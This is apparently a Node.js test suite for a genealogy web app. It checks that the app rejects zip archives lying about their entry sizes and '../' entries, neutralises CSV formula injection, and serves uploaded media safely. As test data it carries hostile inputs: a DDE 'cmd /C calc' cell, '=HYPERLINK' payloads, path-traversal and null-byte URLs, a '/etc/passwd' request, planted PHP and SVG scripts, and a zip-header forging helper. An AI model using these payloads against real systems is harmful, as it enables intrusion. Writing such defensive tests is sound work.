'use strict';
process.env.GENEALOGY_SKIP_REFERENCE = process.env.GENEALOGY_SKIP_REFERENCE || '1';
/**
 * Sécurité des fichiers (envois, imports, exports, médias servis) :   node tests/test-securite-fichiers.js
 * Un vrai « php -S » (port libre) sur une base neuve dans des dossiers temporaires ; noms fictifs (MAZAUD).
 *  1. archive reçue (GedZip, Hérédis, MacFamilyTree zippés) dont l'en-tête MENT sur la taille (« 1 000 octets » pour 40 Mo) :
 *     refusée, et rien de plus gros qu'annoncé n'est écrit (ZipArchive::extractTo écrivait tout) ; une archive normale, même
 *     avec des chemins « ./ », s'importe toujours avec sa photo ;
 *  2. CSV fabriqués par la page (Trésors lots 22, 24, 26, budget de cousinade, « savait signer ») : une cellule « =HYPERLINK(…) »,
 *     « +… », « @… » sort avec une apostrophe devant (pas de formule dans le tableur), avec ou sans LCNDA_APP.csvSafe ;
 *  3. media/ servi par router.php : un .php, un .svg, un .html n'y sont ni exécutés ni affichés comme une page (téléchargement,
 *     nosniff) ; « ../ », « %2e%2e », octet nul, antislash, lien symbolique : refusés.
 */
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const net = require('node:net');
const path = require('node:path');
const vm = require('node:vm');
const crypto = require('node:crypto');
const { spawn, spawnSync } = require('node:child_process');
const { findPhp, devBundledPhp, phpRuntimeArgs } = require('../electron/php-server');

const appRoot = path.resolve(__dirname, '..');
const phpPath = findPhp([devBundledPhp()]);
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'lcnda-secu-fichiers-'));
const dir = path.join(tmp, 'data');
const work = path.join(tmp, 'fabrique');
const MEDIA = path.join(dir, 'media');
const envFor = d => ({ ...process.env, GENEALOGY_DATA_DIR: d, GENEALOGY_MEDIA_DIR: path.join(d, 'media'), GENEALOGY_SKIP_REFERENCE: '1' });
fs.mkdirSync(MEDIA, { recursive: true });
fs.mkdirSync(work, { recursive: true });

let passed = 0, failed = 0;
async function step(name, fn) { try { await fn(); passed++; console.log('  ✓ ' + name); } catch (e) { failed++; console.log('  ✗ ' + name + '\n      ' + (e && e.message ? e.message : e)); } }
function php(code, ...args) {
    const r = spawnSync(phpPath, [...phpRuntimeArgs(phpPath), '-r', code, ...args], { cwd: appRoot, encoding: 'utf8', env: envFor(dir), maxBuffer: 64 * 1048576 });
    if (r.status !== 0) throw new Error((r.stderr || r.stdout).trim().slice(0, 800));
    return r.stdout;
}
const DB = path.join(dir, 'genealogy.sqlite');
const sql = q => JSON.parse(php(`$d=new PDO('sqlite:'.$argv[1]);$d->setAttribute(PDO::ATTR_DEFAULT_FETCH_MODE,PDO::FETCH_ASSOC);echo json_encode($d->query($argv[2])->fetchAll(),JSON_UNESCAPED_UNICODE);`, DB, q));
/** Une archive zip fabriquée par PHP : [[nom, contenu (texte ou Buffer)]] */
function makeZip(entries) {
    const spec = path.join(work, 'zip-' + crypto.randomBytes(4).toString('hex') + '.json');
    const out = spec.replace(/\.json$/, '.zip');
    fs.writeFileSync(spec, JSON.stringify(entries.map(([n, c]) => [n, Buffer.from(c).toString('base64')])));
    php('$z=new ZipArchive();$z->open($argv[2],ZipArchive::CREATE|ZipArchive::OVERWRITE);foreach(json_decode(file_get_contents($argv[1]),true) as [$n,$c]){$z->addFromString($n,base64_decode($c));}$z->close();', spec, out);
    return fs.readFileSync(out);
}
/** L'en-tête local et le répertoire central d'une entrée annoncent $size octets (une archive qui ment) */
function lieAboutSize(buf, name, size) {
    const b = Buffer.from(buf), n = Buffer.from(name);
    for (let i = b.indexOf('PK\x03\x04'); i >= 0; i = b.indexOf('PK\x03\x04', i + 4)) { const nl = b.readUInt16LE(i + 26); if (b.subarray(i + 30, i + 30 + nl).equals(n)) b.writeUInt32LE(size, i + 22); }
    for (let i = b.indexOf('PK\x01\x02'); i >= 0; i = b.indexOf('PK\x01\x02', i + 4)) { const nl = b.readUInt16LE(i + 28); if (b.subarray(i + 46, i + 46 + nl).equals(n)) b.writeUInt32LE(size, i + 24); }
    return b;
}
const freePort = () => new Promise(res => { const s = net.createServer(); s.listen(0, '127.0.0.1', () => { const p = s.address().port; s.close(() => res(p)); }); });
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==', 'base64');
/** les dossiers temporaires d'import (gedzip_…, heredis_…, mftpkg_…) qui restent */
const leftovers = () => fs.readdirSync(os.tmpdir()).filter(n => /^(gedzip|heredis|mftpkg)_/.test(n)).sort();

(async () => {
    {
        const r = spawnSync(phpPath, [...phpRuntimeArgs(phpPath), '-r', String.raw`
require 'lib/paths.php';
$p = new PDO('sqlite:'.DATA_DIR.'/genealogy.sqlite'); $p->exec(file_get_contents(APP_ROOT.'/data/schema.sql')); $p = null;
require 'lib/bootstrap.php'; db(); echo 'ok';`], { cwd: appRoot, encoding: 'utf8', env: envFor(dir) });
        if (r.status !== 0 || !/ok$/.test(r.stdout)) { console.error(r.stderr || r.stdout); process.exit(1); }
    }
    const port = await freePort();
    const base = `http://127.0.0.1:${port}/`;
    const proc = spawn(phpPath, [...phpRuntimeArgs(phpPath), '-d', 'upload_max_filesize=64M', '-d', 'post_max_size=64M', '-S', `127.0.0.1:${port}`, '-t', appRoot, path.join(appRoot, 'router.php')], { cwd: appRoot, env: { ...envFor(dir), PHP_CLI_SERVER_WORKERS: '2' }, stdio: ['ignore', 'ignore', 'pipe'] });
    proc.stderr.on('data', () => {});
    try {
        for (let i = 0; i < 100; i++) { try { await fetch(base + 'api.php?action=kiosk_state'); break; } catch (_) { await new Promise(r => setTimeout(r, 100)); } }
        let cookie = '';
        const html = await (await fetch(base).then(r => { cookie = (r.headers.get('set-cookie') || '').split(';')[0]; return r; })).text();
        const csrf = JSON.parse(html.match(/window\.INSTALL_CSRF = ("[^"]*")/)[1]);
        const parse = async r => { const t = await r.text(); try { return JSON.parse(t); } catch (_) { return { _raw: t.slice(0, 500) }; } };
        const upload = async (action, buf, name) => { const fd = new FormData(); fd.append('file', new Blob([buf]), name); fd.append('csrf', csrf); const r = await fetch(`${base}api.php?action=${action}`, { method: 'POST', headers: { Cookie: cookie, 'X-CSRF-Token': csrf }, body: fd }); return { status: r.status, body: await parse(r) }; };
        const get = async q => { const r = await fetch(base + q, { headers: { Cookie: cookie }, redirect: 'manual' }); const buf = Buffer.from(await r.arrayBuffer()); return { status: r.status, headers: r.headers, text: buf.toString('utf8') }; };

        // ── 1. archive qui ment sur sa taille ──
        await step('GedZip dont l’en-tête ment (« 1 000 octets » pour 40 Mo) : refusé, rien de plus gros qu’annoncé n’est écrit', async () => {
            const before = leftovers();
            const zip = lieAboutSize(makeZip([['famille.ged', '0 HEAD\n1 CHAR UTF-8\n0 @I1@ INDI\n1 NAME Pierre /BOMBE/\n0 TRLR\n'], ['media/grosse.jpg', Buffer.alloc(40 * 1048576)]]), 'media/grosse.jpg', 1000);
            assert.ok(zip.length < 1048576, 'l’archive piégée est petite : ' + zip.length);
            const r = await upload('import_package', zip, 'famille.zip');
            assert.ok(r.status >= 400 && r.body.error, JSON.stringify(r.body).slice(0, 300));
            assert.match(String(r.body.error || ''), /plus gros qu’annoncé|abîmé/);
            assert.equal(sql("SELECT count(*) AS n FROM persons WHERE last_name='BOMBE'")[0].n, 0, 'rien n’est importé');
            assert.deepEqual(leftovers(), before, 'le dossier temporaire est effacé');
            assert.ok(!fs.readdirSync(MEDIA).some(f => fs.statSync(path.join(MEDIA, f)).size > 2 * 1048576), 'un gros fichier est arrivé dans les médias');
        });
        await step('MacFamilyTree zippé dont l’en-tête ment : refusé aussi', async () => {
            const zip = lieAboutSize(makeZip([['famille.mftpkg/database', Buffer.alloc(30 * 1048576)]]), 'famille.mftpkg/database', 500);
            const r = await upload('import_package', zip, 'famille.zip');
            assert.ok(r.status >= 400 && r.body.error, JSON.stringify(r.body).slice(0, 300));
            assert.match(String(r.body.error || ''), /plus gros qu’annoncé|abîmé/);
        });
        await step('GedZip normal (chemins « ./ », photo dans un sous-dossier) : importé avec sa photo, comme avant', async () => {
            const zip = makeZip([['./famille/', ''], ['./famille/famille.ged', '0 HEAD\n1 CHAR UTF-8\n0 @I1@ INDI\n1 NAME Jean /MAZAUD/\n1 OBJE\n2 FILE media/portrait-mazaud.png\n0 TRLR\n'], ['famille/media/portrait-mazaud.png', PNG]]);
            const r = await upload('import_package', zip, 'famille.zip');
            assert.equal(r.status, 200, JSON.stringify(r.body).slice(0, 300));
            assert.equal(r.body.stats.persons, 1);
            assert.equal(r.body.stats.media, 1, 'la photo est prise');
            assert.equal(r.body.stats.media_missing, 0);
            const m = sql("SELECT filename FROM media ORDER BY id DESC LIMIT 1")[0];
            assert.ok(m && fs.existsSync(path.join(MEDIA, m.filename)), 'le fichier de la photo est dans les médias');
            assert.ok(fs.readFileSync(path.join(MEDIA, m.filename)).equals(PNG), 'la photo est intacte');
        });
        await step('GedZip avec « ../ » : refusé avant d’ouvrir (chemin interdit)', async () => {
            const zip = makeZip([['famille.ged', '0 HEAD\n0 TRLR\n'], ['../../evade.jpg', PNG]]);
            const r = await upload('import_package', zip, 'famille.zip');
            assert.ok(r.status >= 400 && r.body.error, JSON.stringify(r.body).slice(0, 300));
            assert.match(String(r.body.error || ''), /chemin interdit/);
            assert.ok(!fs.existsSync(path.join(os.tmpdir(), 'evade.jpg')));
        });

        // ── 2. CSV fabriqués par la page ──
        await step('CSV des Trésors (lots 22, 24, 26) : « =HYPERLINK », « +… », « @… » sortent en texte (apostrophe), avec ou sans LCNDA_APP', async () => {
            const appJs = fs.readFileSync(path.join(appRoot, 'assets/js/app.js'), 'utf8');
            const safeSrc = appJs.match(/function csvSafe\(v\)\{[\s\S]*?\n {4}\}/);
            assert.ok(safeSrc, 'csvSafe introuvable dans app.js');
            const csvSafe = vm.runInNewContext('(' + safeSrc[0] + ')');
            for (const n of ['22', '24', '26']) {
                for (const withApp of [true, false]) {
                    const win = { Blob, LCNDA_EXT: {}, document: {}, addEventListener() {}, setTimeout, console };
                    if (withApp) win.LCNDA_APP = { csvSafe };
                    win.window = win;
                    vm.runInContext(fs.readFileSync(path.join(appRoot, `assets/js/heritage-tresors-lot${n}.js`), 'utf8'), vm.createContext(win));
                    const X = win.LCNDA_EXT['L' + n];
                    assert.ok(X && typeof X.csv === 'function', 'L' + n + '.csv');
                    const text = await X.csv([['=HYPERLINK("http://exemple.invalid/?"&A2,"clic")', '+cmd|\' /C calc\'!A0', '@SOMME(1)', 'MAZAUD', 12, '-3']]).text();
                    const cells = text.replace(/^\uFEFF/, '').split(';').map(c => c.replace(/^"|"$/g, ''));
                    assert.ok(cells[0].startsWith("'="), `lot ${n} (${withApp ? 'avec' : 'sans'} LCNDA_APP) : ${cells[0]}`);
                    assert.ok(cells[1].startsWith("'+"), `lot ${n} : ${cells[1]}`);
                    assert.ok(cells[2].startsWith("'@"), `lot ${n} : ${cells[2]}`);
                    assert.equal(cells[3], 'MAZAUD');
                    assert.equal(cells[4], '12');
                    if (withApp) assert.equal(cells[5], '-3', 'un vrai nombre négatif reste un nombre');
                }
            }
        });
        await step('CSV du budget de cousinade et de « savait signer » : passent par csvSafe', async () => {
            const cv = fs.readFileSync(path.join(appRoot, 'assets/js/heritage-cousinade-v4b.js'), 'utf8');
            assert.match(cv.match(/const csvOf = [^\n]*/)[0], /csvSafe/);
            const vs = fs.readFileSync(path.join(appRoot, 'assets/js/heritage-vector-seal.js'), 'utf8');
            assert.match(vs.match(/b\.dataset\.x === 'csv'[^\n]*/)[0], /csvSafe/);
        });
        await step('Tous les CSV fabriqués par la page passent par une protection (csvCell, csvSafe, LCNDA_SHEET…)', async () => {
            const js = path.join(appRoot, 'assets/js');
            const SAFE = /csvCell|csvSafe|LCNDA_SHEET|\^\[=\+\\-@|toCSV\(|journalCsv|rgpdCsv|toMovebank|reportCsv|\[=\+\\-@\]|gpCsvCell|archiveDigestCsvTemplate/;
            const bad = [];
            for (const f of fs.readdirSync(js).filter(n => n.endsWith('.js'))) {
                const src = fs.readFileSync(path.join(js, f), 'utf8');
                if (!/new Blob\(\[[^\]]*\][^)]*text\/csv/.test(src) && !/text\/csv;charset=utf-8'\}\)/.test(src)) continue;
                if (!SAFE.test(src)) bad.push(f);
            }
            assert.deepEqual(bad, [], 'CSV sans protection contre les formules : ' + bad.join(', '));
        });

        // ── 3. media/ servi par router.php ──
        await step('media/ : .php, .svg, .html ni exécutés ni affichés comme une page ; « ../ », octet nul, lien symbolique refusés', async () => {
            fs.writeFileSync(path.join(MEDIA, 'piege.php'), '<?php echo "PWN" . (40 + 2);');
            fs.writeFileSync(path.join(MEDIA, 'piege.svg'), '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>');
            fs.writeFileSync(path.join(MEDIA, 'piege.html'), '<script>alert(1)</script>');
            fs.writeFileSync(path.join(MEDIA, 'photo.jpg'), PNG);
            try { fs.symlinkSync(DB, path.join(MEDIA, 'lien.jpg')); } catch (_) {}
            const php = await get('media/piege.php');
            assert.ok(!php.text.includes('PWN42'), 'le PHP de media/ a été exécuté');
            for (const f of ['piege.php', 'piege.svg', 'piege.html']) {
                const r = await get('media/' + f);
                assert.equal(r.headers.get('content-type'), 'application/octet-stream', f + ' : ' + r.headers.get('content-type'));
                assert.equal(r.headers.get('x-content-type-options'), 'nosniff', f);
            }
            assert.equal((await get('media/photo.jpg')).headers.get('content-type'), 'image/jpeg');
            if (fs.existsSync(path.join(MEDIA, 'lien.jpg'))) assert.equal((await get('media/lien.jpg')).status, 404, 'un lien qui sort des médias est servi');
            for (const u of ['media/..%2fgenealogy.sqlite', 'media/photo.jpg%00.php', 'media/%5c..%5cgenealogy.sqlite']) {
                assert.equal((await get(u)).status, 400, u);
            }
            for (const u of ['data/genealogy.sqlite', 'lib/bootstrap.php', 'LIB/bootstrap.php', '.git/config', 'media//etc/passwd']) {
                assert.equal((await get(u)).status, 404, u);
            }
        });
    } finally {
        proc.kill('SIGTERM');
        try { fs.rmSync(tmp, { recursive: true, force: true }); } catch (_) {}
    }
    console.log(`\n${passed} réussi(s), ${failed} échoué(s)`);
    process.exit(failed ? 1 : 0);
})().catch(e => { console.error(e); process.exit(1); });
